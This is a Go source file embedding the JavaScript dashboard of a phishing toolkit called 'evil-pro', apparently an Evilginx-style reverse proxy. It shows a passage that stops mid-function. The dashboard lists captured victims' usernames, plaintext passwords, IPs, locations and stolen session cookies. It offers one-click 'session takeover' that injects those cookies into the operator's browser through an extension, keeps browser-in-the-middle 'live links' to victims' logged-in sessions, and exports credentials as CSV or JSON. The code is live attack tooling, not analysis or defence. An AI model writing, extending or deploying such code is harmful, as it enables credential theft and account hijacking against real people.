package core

// panelJS is the single-page app served at /static/app.js.
// The Dashboard is intentionally Sessions-only: operators manage phishlets,
// lures, redirects, blacklist and settings from the Control Panel instead, so
// end users get the least possible surface. The full REST API is still served.
// NOTE: no backticks are used inside (Go raw string); string building uses '+' only.
const panelJS = `'use strict';
/* evil-pro dashboard - sessions only */

var $ = function (s, r) { return (r || document).querySelector(s); };
var $$ = function (s, r) { return Array.prototype.slice.call((r || document).querySelectorAll(s)); };
function esc(v) {
  if (v === null || v === undefined) return '';
  return String(v).replace(/[&<>"']/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c];
  });
}
function fmtTime(ts) { if (!ts) return '--'; try { return new Date(ts * 1000).toLocaleString(); } catch (e) { return '--'; } }
function ago(ts) {
  if (!ts) return '--';
  var s = Math.floor(Date.now() / 1000) - ts;
  if (s < 60) return s + 's ago';
  if (s < 3600) return Math.floor(s / 60) + 'm ago';
  if (s < 86400) return Math.floor(s / 3600) + 'h ago';
  return Math.floor(s / 86400) + 'd ago';
}
function toast(msg, kind) {
  var el = document.createElement('div');
  el.className = 't ' + (kind || 'info');
  el.textContent = msg;
  $('#toast').appendChild(el);
  setTimeout(function () { el.remove(); }, 3200);
}
function copy(text) {
  if (!text) return;
  navigator.clipboard.writeText(text).then(function () { toast('Copied', 'info'); }, function () { toast('Copy failed', 'err'); });
}

async function api(method, path, body) {
  var opt = { method: method, headers: {} };
  if (body !== undefined) { opt.headers['Content-Type'] = 'application/json'; opt.body = JSON.stringify(body); }
  // a lure-scoped view carries lure=…&k=… on the page URL; forward it, or the
  // server cannot tell the scope and answers with every lure's sessions
  var scope = '';
  try {
    var q = new URLSearchParams(location.search);
    if (q.get('lure') && q.get('k')) {
      scope = 'lure=' + encodeURIComponent(q.get('lure')) + '&k=' + encodeURIComponent(q.get('k'));
    }
  } catch (e) {}
  if (scope) { path += (path.indexOf('?') < 0 ? '?' : '&') + scope; }
  var r;
  try { r = await fetch(path, opt); } catch (e) { throw new Error('Network error - could not reach the server'); }
  if (r.status === 401) { location.href = '/login'; throw new Error('unauthorized'); }
  var ct = r.headers.get('content-type') || '';
  var data = null;
  if (ct.indexOf('json') >= 0) { try { data = await r.json(); } catch (e) { data = null; } }
  else { try { data = await r.text(); } catch (e) { data = ''; } }
  if (!r.ok) {
    var msg = (data && data.error) || (typeof data === 'string' && data.length && data.length < 240 ? data : '') || r.statusText || ('HTTP ' + r.status);
    throw new Error(msg);
  }
  return data;
}
var API = {
  get: function (p) { return api('GET', p); },
  post: function (p, b) { return api('POST', p, b || {}); },
  del: function (p) { return api('DELETE', p); }
};

var S = {
  sessions: [], links: [], total: 0, stats: null, view: 'sessions',
  q: { search: '', phishlet: '', tokens: '', stage: '', sort: 'create_time', dir: 'desc' },
  pageNum: 0, pageSize: 25,
  selected: {}, timer: null, ext: false, cur: null
};

/* ---------------- layout ---------------- */
var ICO = {
  sessions: '<circle cx="9" cy="8" r="3.2"/><path d="M3.5 19c0-3 2.5-5 5.5-5s5.5 2 5.5 5"/><path d="M15 6.5h4M15 10h4M15 13.5h4"/>',
  refresh: '<path d="M20 12a8 8 0 1 1-2.3-5.7"/><path d="M20 4v4h-4"/>',
  theme: '<path d="M12 3v1.5M12 19.5V21M4.2 4.2l1 1M18.8 18.8l1 1M3 12h1.5M19.5 12H21M4.2 19.8l1-1M18.8 5.2l1-1"/><circle cx="12" cy="12" r="3.4"/>',
  logout: '<path d="M15 4h3a2 2 0 0 1 2 2v12a2 2 0 0 1-2 2h-3"/><path d="M10 8l-4 4 4 4M6 12h9"/>',
  csv: '<path d="M14 3H7a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h10a2 2 0 0 0 2-2V8z"/><path d="M14 3v5h5"/>',
  menu: '<path d="M4 7h16M4 12h16M4 17h16"/>',
  shield: '<path d="M12 3l7 3v5.2c0 4.3-2.9 8.1-7 9.3-4.1-1.2-7-5-7-9.3V6z"/>',
  key: '<circle cx="8" cy="15" r="3.5"/><path d="M10.6 12.4 20 3M17 6l3 3M14 9l2.5 2.5"/>',
  link: '<path d="M10 13a5 5 0 0 0 7.1 0l2-2a5 5 0 0 0-7.1-7.1l-1.1 1.1"/><path d="M14 11a5 5 0 0 0-7.1 0l-2 2A5 5 0 0 0 12 20.1l1.1-1.1"/>',
  globe: '<circle cx="12" cy="12" r="8.5"/><path d="M3.5 12h17M12 3.5c2.4 2.4 3.7 5.4 3.7 8.5s-1.3 6.1-3.7 8.5c-2.4-2.4-3.7-5.4-3.7-8.5S9.6 5.9 12 3.5z"/>',
  activity: '<path d="M3 12h4l2.5-6 4 12L16 12h5"/>'
};
function ico(n, cls) {
  if (!ICO[n]) return '';
  return '<svg class="ic ' + (cls || '') + '" viewBox="0 0 24 24">' + ICO[n] + '</svg>';
}

function renderChrome() {
  var stats = S.stats || { total_sessions: 0, with_tokens: 0, no_tokens: 0, unique_ips: 0, active_sessions: 0 };
  var rate = stats.total_sessions ? Math.round(stats.with_tokens / stats.total_sessions * 100) : 0;
  $('#side').innerHTML =
    '<div class="side-head">' +
      '<svg class="mark" xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" fill="none" aria-hidden="true"><path d="M13.4 2.6 6 13.2h4.6L9.4 21.4 17 10.6h-4.6z" stroke="currentColor" stroke-width="1.7" stroke-linejoin="round" stroke-linecap="round"/></svg>' +
      '<div class="side-brand">evil-pro<small>dashboard</small></div>' +
    '</div>' +
    '<nav class="nav">' +
      '<div class="nav-group">Monitor</div>' +
      '<div class="nav-item' + (S.view === 'sessions' ? ' active' : '') + '" data-act="view" data-id="sessions">' + ico('sessions') + '<span>Sessions</span><span class="count">' + stats.total_sessions + '</span></div>' +
      '<div class="nav-item' + (S.view === 'bitm' ? ' active' : '') + '" data-act="view" data-id="bitm">' + ico('link') + '<span>Live links</span><span class="count" id="bitmCount">' + (S.links ? S.links.length : 0) + '</span></div>' +
    '</nav>' +
    '<div class="side-foot">' +
      '<span><span class="dot" id="liveDot"></span> live</span>' +
      '<span class="dim" style="font-family:var(--mono);font-size:10px">' + rate + '% hit</span>' +
    '</div>';

  if (S.view === 'bitm') {
    $('#pageTitle').textContent = 'Live links';
    $('#pageDesc').textContent = (S.links ? S.links.length : 0) + ' saved live links · kept separately from cookie history';
    $('#topActions').innerHTML =
      '<button class="btn sm" data-act="theme" title="Toggle light/dark">' + ico('theme') + '</button>' +
      '<button class="btn sm" data-act="refresh">' + ico('refresh') + ' Refresh</button>' +
      '<button class="btn sm" data-act="logout">' + ico('logout') + ' Logout</button>';
  } else {
    $('#pageTitle').textContent = 'Sessions';
    $('#pageDesc').textContent = stats.with_tokens + ' with tokens · ' + stats.unique_ips + ' unique IPs · ' + stats.active_sessions + ' active now';
    $('#topActions').innerHTML =
      '<button class="btn sm" data-act="theme" title="Toggle light/dark">' + ico('theme') + '</button>' +
      '<button class="btn sm" data-act="export" data-id="csv">' + ico('csv') + ' CSV</button>' +
      '<button class="btn sm" data-act="export" data-id="json">JSON</button>' +
      '<button class="btn sm" data-act="refresh">' + ico('refresh') + ' Refresh</button>' +
      '<button class="btn sm" data-act="logout">' + ico('logout') + ' Logout</button>';
  }
}

/* ---------------- compact stats ---------------- */
function statCard(icon, label, value, sub, tone) {
  return '<div class="statcard ' + (tone || '') + '">' +
    '<span class="chipico">' + ico(icon) + '</span>' +
    '<div><div class="sl">' + esc(label) + '</div><div class="sv">' + esc(value) + '</div>' +
    (sub ? '<div class="ss">' + esc(sub) + '</div>' : '') + '</div></div>';
}
function statStrip() {
  var s = S.stats || {};
  var total = s.total_sessions || 0;
  var auth = s.authenticated || 0;
  var partial = s.partial || 0;
  var pct = total ? Math.round(auth / total * 100) : 0;
  return '<div class="grid stats mb14">' +
    statCard('shield', 'Authenticated', auth, pct + '% of sessions', auth ? 'live' : '') +
    statCard('key', 'Partial', partial, 'email or password only', partial ? 'hot' : '') +
    statCard('sessions', 'Sessions', total, 'total seen', '') +
    statCard('activity', 'Active now', s.active_sessions || 0, 'seen in the last 5 min', s.active_sessions ? 'live' : '') +
  '</div>';
}

/* ---------------- sessions ---------------- */
async function render() {
  try {
    var ae = document.activeElement, activeId = '', selA = null, selB = null;
    if (ae && ae.id && document.getElementById('content').contains(ae)) {
      activeId = ae.id;
      try { selA = ae.selectionStart; selB = ae.selectionEnd; } catch (e) {}
    }
    try { S.stats = await API.get('/api/v1/overview'); } catch (e) {}
    renderChrome();
    if (S.view === 'bitm') { await renderBitmLinksView(); return; }
    var q = 'limit=' + S.pageSize + '&offset=' + (S.pageNum * S.pageSize) +
      '&search=' + encodeURIComponent(S.q.search) + '&phishlet=' + encodeURIComponent(S.q.phishlet) +
      '&stage=' + encodeURIComponent(S.q.stage) + '&sort=' + S.q.sort + '&dir=' + S.q.dir;
    var d = await API.get('/api/v1/sessions?' + q);
    S.sessions = d.sessions; S.total = d.total;
    pushSessions();
    var pages = Math.max(1, Math.ceil(d.total / S.pageSize));
    if (!d.sessions.length && S.pageNum > 0) {
      var lastPage = Math.max(0, Math.ceil(d.total / S.pageSize) - 1);
      if (lastPage !== S.pageNum) { S.pageNum = lastPage; return render(); }
    }
    var phopts = (d.phishlets || []).map(function (p) { return '<option value="' + esc(p) + '"' + (S.q.phishlet === p ? ' selected' : '') + '>' + esc(p) + '</option>'; }).join('');
    var stages = [['', 'All stages'], ['usable', 'Authenticated only'], ['partial', 'Email / password only'], ['credentials', 'Password entered'], ['email', 'Email only'], ['visited', 'Visited only']].map(function (t) {
      return '<option value="' + t[0] + '"' + (S.q.stage === t[0] ? ' selected' : '') + '>' + t[1] + '</option>';
    }).join('');

    $('#content').innerHTML =
      statStrip() +
      '<div class="toolbar">' +
        '<div class="search grow"><input id="fSearch" placeholder="Search username, password, IP, user-agent…" value="' + esc(S.q.search) + '"></div>' +
        '<select id="fPl" style="width:auto"><option value="">All phishlets</option>' + phopts + '</select>' +
        '<select id="fStage" style="width:auto">' + stages + '</select>' +
        '<span class="dim mono">' + d.total + ' result' + (d.total === 1 ? '' : 's') + '</span>' +
      '</div>' +
      '<div class="card pad0">' + sessionsTable(d.sessions) + '</div>' +
      '<div class="toolbar mt14">' +
        '<div class="bulk"><span class="dim mono" id="selCount">0 selected</span>' +
        '<button class="btn sm danger" data-act="bulk-del" id="bulkBtn" style="display:none">Delete selected</button>' +
        '<button class="btn sm danger" data-act="sessions-clear">Clear all</button></div>' +
        '<span class="dim mono" style="margin-left:auto">Page ' + (S.pageNum + 1) + ' / ' + pages + '</span>' +
        '<div class="actions">' +
          '<button class="btn sm" data-act="pg" data-id="prev"' + (S.pageNum <= 0 ? ' disabled' : '') + '>← Prev</button>' +
          '<button class="btn sm" data-act="pg" data-id="next"' + (S.pageNum + 1 >= pages ? ' disabled' : '') + '>Next →</button>' +
        '</div>' +
      '</div>';

    var f = $('#fSearch'); if (f) f.oninput = function () { S.q.search = this.value; S.pageNum = 0; debounce(render, 280); };
    var p = $('#fPl'); if (p) p.onchange = function () { S.q.phishlet = this.value; S.pageNum = 0; render(); };
    var st = $('#fStage'); if (st) st.onchange = function () { S.q.stage = this.value; S.pageNum = 0; render(); };
    if (activeId) {
      var ra = document.getElementById(activeId);
      if (ra) {
        try { ra.focus(); if (selA !== null && ra.setSelectionRange) ra.setSelectionRange(selA, selB); } catch (e) {}
      }
    }
    updSel();
  } catch (e) {
    $('#content').innerHTML = '<div class="empty"><div class="big">⚠</div>' + esc(e.message || e) + '</div>';
  }
}
function bitmStatusBadge(l) {
  var st = l.status || '';
  if (l.live) return '<span class="badge ok">live browser</span>';
  if (st === 'verified') return '<span class="badge ok">verified</span>';
  if (st === 'needs_review') return '<span class="badge warn">review</span>';
  if (st === 'pending') return '<span class="badge mut">pending</span>';
  if (st === 'saved') return '<span class="badge acc">saved</span>';
  if (st === 'profile_missing') return '<span class="badge err">profile missing</span>';
  return '<span class="badge mut">' + esc(st || 'archived') + '</span>';
}
async function renderBitmLinksView() {
  var d = await API.get('/api/v1/bitm-links');
  S.links = d.links || [];
  pushLinks();
  var bc = document.getElementById('bitmCount'); if (bc) bc.textContent = S.links.length;
  var pd = document.getElementById('pageDesc'); if (pd) pd.textContent = S.links.length + ' saved live links · kept separately from cookie history';
  var h = '';
  if (!S.links.length) {
    h = '<div class="card"><div class="empty"><div class="big">◇</div>No live links yet.<div class="hint mt8">Only BitM sessions with real cookies are saved here: verified logins and sessions kept for review. Pending or invalid sessions are not stored. Clearing session history keeps these live links and their browser profiles.</div></div></div>';
  } else {
    h = '<div class="card pad0"><table><thead><tr><th>User</th><th>Provider / type</th><th>Status</th><th>Live link</th><th>Updated</th><th></th></tr></thead><tbody>';
    S.links.forEach(function (l) {
      var userCell = l.username ? esc(l.username) : (l.lead_email ? esc(l.lead_email) : '<span class="dim">unknown user</span>');
      if (l.label) userCell = '<span class="badge mut" style="margin-right:6px">' + esc(l.label) + '</span>' + userCell;
      if (l.password) userCell += '<div class="mono dim" style="font-size:11px;margin-top:2px">' + esc(l.password) + '</div>';
      if (l.campaign) userCell += '<div class="dim" style="font-size:11px;margin-top:2px">campaign: ' + esc(l.campaign) + '</div>';
      var prov = '<span class="badge acc">' + esc(l.kind === 'dynamic' ? 'dynamic' : (l.phishlet || 'bitm')) + '</span>';
      if (l.provider_label) prov += '<div class="dim" style="font-size:11px;margin-top:3px">' + esc(l.provider_label) + '</div>';
      if (l.provider_host) prov += '<div class="dim mono" style="font-size:11px;margin-top:3px">' + esc(l.provider_host) + '</div>';
      var linkCell = l.takeover_url ? '<span class="copy mono trunc" style="display:inline-block;max-width:320px;vertical-align:middle" data-act="copy" data-copy="' + esc(l.takeover_url) + '" title="' + esc(l.takeover_url) + '">' + esc(l.takeover_url) + '</span>' : '<span class="dim">no link</span>';
      var actions = '';
      if (l.can_transfer && l.cookie_count > 0) {
        actions += '<button class="btn xs primary" data-act="transfer-link-local" data-id="' + esc(l.token) + '" title="Inject this live link into your local browser; the live link stays untouched">Transfer locally</button>';
      }
      if (l.takeover_url) {
        actions += '<button class="btn xs primary" data-act="open-target" data-copy="' + esc(l.takeover_url) + '">Open</button>' +
                   '<button class="btn xs" data-act="copy" data-copy="' + esc(l.takeover_url) + '">Copy</button>';
      }
      actions += '<button class="btn xs" data-act="bitm-rename" data-id="' + esc(l.token) + '">Label</button>' +
                 '<button class="btn xs danger" data-act="bitm-del" data-id="' + esc(l.token) + '">Delete</button>';
      h += '<tr>' +
        '<td>' + userCell + '</td>' +
        '<td>' + prov + '</td>' +
        '<td>' + bitmStatusBadge(l) + '</td>' +
        '<td>' + linkCell + '</td>' +
        '<td class="dim" title="' + esc(fmtTime(l.updated_at)) + '">' + ago(l.updated_at) + '</td>' +
        '<td class="right actions">' + actions + '</td>' +
        '</tr>';
    });
    h += '</tbody></table></div>';
  }
  $('#content').innerHTML =
    '<div class="card mb14" style="padding:14px 16px"><div class="hint" style="line-height:1.55">Live links are saved separately from session history and cookies, and only when a BitM capture has real cookies with status <b>verified</b> or <b>needs review</b>. Clearing sessions in <b>Sessions</b> keeps these links and their saved browser profiles. Deleting a live link closes its browser and removes its profile from this server.</div>' +
    (S.links.length ? '<div class="actions mt10"><button class="btn sm danger" data-act="bitm-clear">Delete all live links</button></div>' : '') +
    '</div>' + h;
}
function stageBadge(s) {
  var st = s.stage === undefined ? 0 : s.stage;
  if (st >= 3 && s.usable) return '<span class="badge ok" title="login confirmed and the auth cookies are held">auth</span>';
  if (st >= 3) return '<span class="badge warn" title="' + esc(s.usable_reason || 'provider confirmed but no auth cookie arrived') + '">auth, no cookie</span>';
  if (st === 2) return '<span class="badge acc" title="credentials entered but the provider never confirmed the login">password only</span>';
  if (st === 1) return '<span class="badge mut" title="only the email was submitted">email only</span>';
  return '<span class="badge mut" style="opacity:.7" title="landed, nothing submitted">visited</span>';
}
function sessionsTable(list) {
  if (!list.length) return '<div class="empty"><div class="big">◌</div>No sessions yet.</div>';
  var h = '<table><thead><tr>' +
    '<th style="width:34px"><input type="checkbox" id="selAll" data-act="selall"></th>' +
    '<th>ID</th><th>Phishlet</th><th>Username</th><th>Password</th><th>IP</th><th>Location</th><th>Tokens</th><th>Captured</th><th></th>' +
    '</tr></thead><tbody>';
  list.forEach(function (s) {
    var geo = s.geo ? ((s.geo.city ? s.geo.city + ', ' : '') + (s.geo.country || '')) : '';
    h += '<tr class="clickable" data-act="sess" data-id="' + s.id + '">' +
      '<td><input type="checkbox" class="chk" data-act="sel" data-id="' + s.id + '"' + (S.selected[s.id] ? ' checked' : '') + '></td>' +
      '<td class="mono dim">#' + s.id + '</td>' +
      '<td><span class="badge acc">' + esc(s.phishlet) + '</span>' + (s.custom && s.custom.provider_label ? '<div class="dim" style="font-size:11px;margin-top:2px">' + esc(s.custom.provider_label) + '</div>' : '') + '</td>' +
      '<td class="mono"><span class="copy" data-act="copy" data-copy="' + esc(s.username) + '">' + (esc(s.username) || '<span class="dim">--</span>') + '</span></td>' +
      '<td class="mono">' + (s.password ? '<span class="copy" data-act="copy" data-copy="' + esc(s.password) + '">' + esc(s.password) + '</span>' : '<span class="dim">--</span>') + '</td>' +
      '<td class="mono">' + esc(s.remote_addr) + '</td>' +
      '<td class="trunc">' + esc(geo || '--') + '</td>' +
      '<td>' + stageBadge(s) + '</td>' +
      '<td class="dim" title="' + esc(fmtTime(s.create_time)) + '">' + ago(s.create_time) + '</td>' +
      '<td class="right"><button class="btn xs" data-act="sess" data-id="' + s.id + '">Open</button></td>' +
      '</tr>';
  });
  return h + '</tbody></table>';
}

/* ---------------- drawer ---------------- */
function openDrawer(title, body, actions) {
  $('#drawerHead').innerHTML = '<h3>' + title + '</h3><div class="actions" style="margin-left:auto">' + (actions || '') + '<button class="btn sm" data-act="drawer-close">✕</button></div>';
  $('#drawerBody').innerHTML = body;
  $('#drawer').classList.add('open'); $('#scrim').classList.add('open');
}
function closeDrawer() { $('#drawer').classList.remove('open'); $('#scrim').classList.remove('open'); }
function closeSide() { var s = document.getElementById('side'); if (s) s.classList.remove('open'); if (!$('#drawer').classList.contains('open') && !$('#modal').classList.contains('open')) $('#scrim').classList.remove('open'); }

async function openSession(id) {
  var s = await API.get('/api/v1/sessions/' + id);
  S.cur = s;
  window.postMessage({ type: 'SESSION_SELECT', payload: { sessionId: s.id, phishlet: s.phishlet, hasTokens: s.has_tokens, stage: s.stage, usable: s.usable } }, '*');
  var geo = s.geo ? ((s.geo.city ? s.geo.city + ', ' : '') + (s.geo.country || '') + (s.geo.isp ? ' · ' + s.geo.isp : '') + (s.geo.vpn ? ' [VPN]' : '') + (s.geo.datacenter ? ' [DC]' : '')) : '-';
  var tok = s.tokens && Object.keys(s.tokens).length ? JSON.stringify(s.tokens, null, 2) : '(none)';
  var body = '<div class="kv">' +
      row('Username', s.username || '-', s.username) + row('Password', s.password || '-', s.password) +
      (s.custom && (s.custom.provider_label || s.custom.provider_host) ? row('Provider', s.custom.provider_label || s.custom.provider_host) : '') +
      row('Status', (s.stage_name || 'visited') + (s.usable ? '' : ' (not confirmed)')) +      row('IP', s.remote_addr || '-') + row('Location', geo) +
      row('Captured', fmtTime(s.create_time)) + row('Landing URL', s.landing_url || '-') +
      (s.custom && s.custom.bitm_takeover_url ? row('Live link', s.custom.bitm_takeover_url, s.custom.bitm_takeover_url) : '') +
    '</div>' +
    (s.usable ? '' : '<div class="note warn mt8"><b>Not usable.</b> ' + esc(s.usable_reason || 'no cookie evidence') +
      (s.missing_cookies && s.missing_cookies.length ? '<div class="mt8 mono" style="font-size:11px">missing: ' + esc(s.missing_cookies.join(', ')) + '</div>' : '') +
      '<div class="mt8">Taking over may still work, but the provider never confirmed this login with a cookie.</div></div>') +
    '<div class="field mt14"><label>User agent</label><div class="pre">' + esc(s.useragent || '-') + '</div></div>' +
    '<div class="field"><label>Cookies ' + (s.has_tokens ? '<span class="badge ' + (s.usable ? 'ok' : 'mut') + '">' + s.token_count + ' stored</span>' : '<span class="badge mut">none</span>') + '</label><div class="pre">' + esc(tok) + '</div></div>';
  openDrawer('Session #' + s.id + ' · ' + esc(s.phishlet), body,
    (s.custom && s.custom.bitm_takeover_url ? '<button class="btn sm primary" data-act="open-target" data-copy="' + esc(s.custom.bitm_takeover_url) + '">Open BitM</button>' : '') +
    (s.has_tokens && s.stage >= 2 ? '<button class="btn sm ' + (s.usable ? 'primary' : '') + '" data-act="transfer-local" data-id="' + s.id + '">Transfer locally</button>' : '') +
    '<button class="btn sm" data-act="sess-export" data-id="' + s.id + '">Cookies JSON</button>' +
    '<button class="btn sm danger" data-act="sess-del" data-id="' + s.id + '">Delete</button>');
  function row(k, v, copyv) {
    return '<span class="k">' + esc(k) + '</span><span class="v' + (copyv ? ' copy" data-act="copy" data-copy="' + esc(copyv) : '') + '">' + esc(v) + '</span>';
  }
}

/* ---------------- inject (extension bridge) ---------------- */
document.addEventListener('ext-ready', function () {
  S.ext = true;
  pushSessions();
  pushLinks();
  window.postMessage({ type: 'EXT_QUERY' }, '*');
  if (!S.links || !S.links.length) {
    API.get('/api/v1/bitm-links').then(function (d) { S.links = d.links || []; pushLinks(); }, function () {});
  }
});
window.addEventListener('ext-state', function (e) {
  var d = e.detail || {};
  S.ext = true;
  S.extMode = d.mode || '';
  S.extCanProfile = !!d.canProfile;
});
// Probe once on load: if the content script ran before this page script, the
// ext-ready event was missed; content.js answers EXT_QUERY with ext-state.
try { window.postMessage({ type: 'EXT_QUERY' }, '*'); } catch (e) {}
// The extension was reloaded/updated: this tab's content script is now dead.
document.addEventListener('ext-gone', function () {
  if (!S.ext) return;
  S.ext = false;
  toast('Extension was reloaded - refresh this page to reconnect', 'err');
});
window.addEventListener('inject-result', function (e) {
  var r = e.detail || {}; var el = $('#injResult');
  if (el) {
    if (r.error) { el.innerHTML = '<div class="badge err">' + esc(r.error) + '</div>'; }
    else {
      el.innerHTML = '<div class="badge ok">' + (r.success || 0) + ' cookies transferred to ' + esc(r.where || 'your local browser') +
        (r.failed ? '</div><div class="badge warn mt8">' + r.failed + ' could not be set' : '') + '</div>' +
        (r.cleared ? '<div class="hint mt8">' + r.cleared + ' stale cookies cleared first</div>' : '');
    }
  }
  if (r.error) toast(r.error, 'err');
  else if (r.success) toast('Session transferred locally', 'ok');
});
// Give the extension the session list: feeds its badge, recent list and auto-open.
function pushSessions() {
  if (!S.ext || !S.sessions) return;
  window.postMessage({
    type: 'SESSIONS',
    payload: S.sessions.map(function (s) {
      return { id: s.id, username: s.username, phishlet: s.phishlet, has_tokens: s.has_tokens, usable: !!s.usable, stage: s.stage | 0, ip: s.remote_addr, time: s.create_time };
    })
  }, '*');
}
// Give the extension the Live links list too, so it can transfer a saved link
// even after session history was cleared.
function pushLinks() {
  if (!S.ext) return;
  var links = S.links || [];
  window.postMessage({
    type: 'LINKS',
    payload: links.map(function (l) {
      return {
        token: l.token, username: l.username || '', lead_email: l.lead_email || '', label: l.label || '',
        provider_label: l.provider_label || '', provider_host: l.provider_host || '', password: l.password || '',
        kind: l.kind || '', phishlet: l.phishlet || '', status: l.status || '', campaign: l.campaign || '',
        cookie_count: l.cookie_count || 0, session_db_id: l.session_db_id || 0,
        session_exists: !!l.session_exists, can_transfer: !!l.can_transfer,
        takeover_url: l.takeover_url || '', updated_at: l.updated_at || 0
      };
    })
  }, '*');
}
function openInjectModes() {
  var d = S.injectPayload || {};
  if (!d.count) { toast('No cookies to inject', 'err'); return; }
  var mode = S.extMode || '';
  function mb(m, label, title) {
    var primary = mode ? (m === mode) : (m === 'normal');
    return '<button class="btn sm' + (primary ? ' primary' : '') + '" data-act="inj" data-mode="' + m + '" title="' + title + '">' + label + (primary && mode ? ' (default)' : '') + '</button>';
  }
  if (S.ext) {
    openModal('Session takeover',
      '<p class="muted mb14"><b>' + d.count + '</b> cookies ready. Choose where to open it - nothing happens until you pick.</p>' +
      '<div class="actions">' +
        mb('normal', 'New window', 'a new normal window (shares your cookie jar)') +
        mb('incognito', 'Private window', 'a private window with its own cookie jar') +
        mb('here', 'This tab', 'reuse this tab, no new window') +
        (S.extCanProfile ? mb('profile', 'Own profile', 'launch a dedicated browser profile (fully isolated)') : '') +
      '</div>' +
      '<div id="injResult" class="mt14"></div>' +
      '<div class="actions mt14"><button class="btn sm" data-act="copy" data-copy="' + esc(d.cookie_header) + '">Copy Cookie header</button>' +
      '<button class="btn sm" data-act="dl-payload">Download JSON</button></div>');
  } else {
    downloadCookieFile(d);
    openModal('Session takeover',
      '<p class="muted mb14">Cookies downloaded (<b>' + d.count + '</b>). Install the <b>Session Injector</b> extension for one-click takeover, or import them with Cookie-Editor. The extension can also take a pasted JSON or cookie string.</p>' +
      '<div class="actions"><button class="btn sm primary" data-act="ext-download">Download extension</button>' +
      '<button class="btn sm" data-act="open-target" data-copy="' + esc(d.target_url) + '">Open target site</button>' +
      '<button class="btn sm" data-act="copy" data-copy="' + esc(d.cookie_header) + '">Copy Cookie header</button>' +
      '<button class="btn sm" data-act="dl-payload">Download JSON</button></div>');
  }
}
async function inject(id) {
  var d = await API.get('/api/v1/sessions/' + id + '/cookies');
  if (!d.count) { toast('No cookies to inject', 'err'); return; }
  S.injectPayload = d;
  openInjectModes();
}
// One-click local transfer. Never touches the live link: the operator can
// delete it from Live links when they no longer need it.
function transferModal(d, who, warn) {
  S.injectPayload = d;
  var warnHtml = warn ? '<div class="note warn mb14">' + warn + '</div>' : '';
  if (S.ext) {
    openModal('Transfer locally',
      '<p class="muted mb14">Transferring <b>' + esc(who) + '</b> session (<b>' + d.count + '</b> cookies) to your local browser…</p>' +
      warnHtml +
      '<div id="injResult" class="mt14"><span class="dim">Working…</span></div>' +
      '<div class="hint mt14">Your live link stays active - delete it in <b>Live links</b> whenever you want.</div>' +
      '<div class="actions mt14">' +
        '<button class="btn sm" data-act="inject-current">Choose window…</button>' +
        '<button class="btn sm" data-act="dl-payload">Download JSON</button>' +
      '</div>');
    window.postMessage({ type: 'DO_INJECT', payload: d, mode: '' }, '*');
  } else {
    downloadCookieFile(d);
    openModal('Transfer locally',
      '<p class="muted mb14">Cookies downloaded (<b>' + d.count + '</b>) for <b>' + esc(who) + '</b>. Install the <b>Session Injector</b> extension for one-click transfer, or import the JSON with Cookie-Editor.</p>' +
      warnHtml +
      '<div class="hint mt8">Unzip the extension, open <b>chrome://extensions</b>, turn on <b>Developer mode</b>, then <b>Load unpacked</b>. Your live link stays active - delete it in <b>Live links</b> whenever you want.</div>' +
      '<div class="actions mt14"><button class="btn sm primary" data-act="ext-download">Download extension</button>' +
      '<button class="btn sm" data-act="open-target" data-copy="' + esc(d.target_url) + '">Open target site</button>' +
      '<button class="btn sm" data-act="copy" data-copy="' + esc(d.cookie_header) + '">Copy Cookie header</button>' +
      '<button class="btn sm" data-act="dl-payload">Download JSON</button></div>');
  }
}
async function transferLocal(id) {
  var d = await API.get('/api/v1/sessions/' + id + '/cookies');
  if (!d.count) { toast('No cookies to transfer', 'err'); return; }
  var sess = (S.sessions || []).filter(function (x) { return String(x.id) === String(id); })[0];
  var who = (sess && sess.username) || d.username || ('session #' + id);
  var warn = (sess && !sess.usable) ? 'This session is <b>' + esc(sess.stage_name || 'not authenticated') + '</b>. The provider never confirmed the login, so cookies may need a fresh sign-in.' : '';
  transferModal(d, who, warn);
}
async function transferLinkLocal(token) {
  var d = await API.get('/api/v1/bitm-links/' + encodeURIComponent(token) + '/cookies');
  if (!d.count) { toast('Live link has no saved cookies to transfer', 'err'); return; }
  var who = d.username || d.lead_email || ('link ' + String(token).slice(0, 8));
  var extra = d.provider_label ? ' - ' + d.provider_label : '';
  transferModal(d, who + extra, '');
}
function downloadCookieFile(d) {
  var blob = new Blob([JSON.stringify(d.cookies || [], null, 2)], { type: 'application/json' });
  var a = document.createElement('a');
  a.href = URL.createObjectURL(blob);
  a.download = 'session_' + d.session_id + '_cookies.json';
  a.click();
  URL.revokeObjectURL(a.href);
}

function openModal(title, html) {
  $('#modalBox').innerHTML = '<div class="card-head"><h3>' + title + '</h3><button class="btn sm" data-act="modal-close">✕</button></div><div class="card-body">' + html + '</div>';
  $('#modal').classList.add('open');
}
function closeModal() { $('#modal').classList.remove('open'); }

/* ---------------- actions ---------------- */
function run(fn) { (async function () { try { await fn(); } catch (e) { toast(e.message || String(e), 'err'); } })(); }
// scopeURL appends the page's lure/k scope to a URL opened outside API.get
// (window.open does not run the API helper); Basic-Auth scoped viewers send
// the header themselves and need no query params.
function scopeURL(path) {
  try {
    var q = new URLSearchParams(location.search);
    if (q.get('lure') && q.get('k')) {
      path += (path.indexOf('?') < 0 ? '?' : '&') + 'lure=' + encodeURIComponent(q.get('lure')) + '&k=' + encodeURIComponent(q.get('k'));
    }
  } catch (e) {}
  return path;
}
var ACTIONS = {
  refresh: function () { S.stats = null; render(); },
  'drawer-close': closeDrawer,
  'modal-close': closeModal,
  theme: function () {
    var c = document.documentElement.getAttribute('data-theme') === 'light' ? 'dark' : 'light';
    document.documentElement.setAttribute('data-theme', c);
    localStorage.setItem('theme', c);
  },
  logout: function () { run(async function () { await API.post('/api/v1/logout'); location.href = '/login'; }); },
  copy: function (id, el) { copy(el.getAttribute('data-copy')); },
  pg: function (id) { S.pageNum += (id === 'next' ? 1 : -1); render(); },
  view: function (id) { S.view = id === 'bitm' ? 'bitm' : 'sessions'; closeDrawer(); render(); },
  'bitm-open': function (id, el) { window.open(el.getAttribute('data-copy'), '_blank'); },
  'bitm-del': function (id) {
    if (!confirm('Delete this live link and its browser profile?\n\nThis does not affect other links or session history.')) return;
    run(async function () {
      await API.del('/api/v1/bitm-links/' + encodeURIComponent(id));
      toast('Live link deleted', 'ok');
      render();
    });
  },
  'bitm-clear': function () {
    if (!confirm('Delete ALL live links and their browser profiles?\n\nSession history is not affected.')) return;
    run(async function () {
